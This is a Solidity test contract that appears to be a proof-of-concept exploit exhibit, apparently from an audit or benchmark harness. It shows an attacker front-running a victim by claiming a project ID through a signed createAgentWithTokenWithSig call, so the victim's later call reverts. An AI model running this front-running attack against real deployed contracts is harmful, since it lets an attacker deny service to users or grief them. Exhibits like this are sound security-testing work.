// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_295_L07_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    uint256 private attackerPk;
    bytes32 private projectIdBefore;
    bytes32 private projectIdTarget;

    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "https://app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        victim = address(0xBEEF);
        attackerPk = 0xA11CE;
        attacker = vm.addr(attackerPk);
        projectIdBefore = bytes32(uint256(0xA1));
        projectIdTarget = bytes32(uint256(0xB2));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _probeBefore();
        _attack();
        _probeAfter();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _probeBefore() private {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectIdBefore,
            PROPOSAL,
            address(0),
            SERVER,
            address(mockToken)
        );

        vm.prank(victim);
        (bool okBefore, ) = _probe("createAgentWithToken_projectId", address(blueprint), data);
        assertTrue(okBefore, "before probe failed");
    }

    function _attack() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectIdTarget, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(attackerPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectIdTarget,
            PROPOSAL,
            address(0),
            SERVER,
            address(mockToken),
            sig
        );

        assertEq(
            blueprint.getLatestUserProjectID(attacker),
            projectIdTarget,
            "attacker did not claim projectId"
        );
    }

    function _probeAfter() private {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectIdTarget,
            PROPOSAL,
            address(0),
            SERVER,
            address(mockToken)
        );

        vm.prank(victim);
        (bool okAfter, ) = _probe("createAgentWithToken_projectId", address(blueprint), data);
        assertFalse(okAfter, "after probe should revert");
    }
}
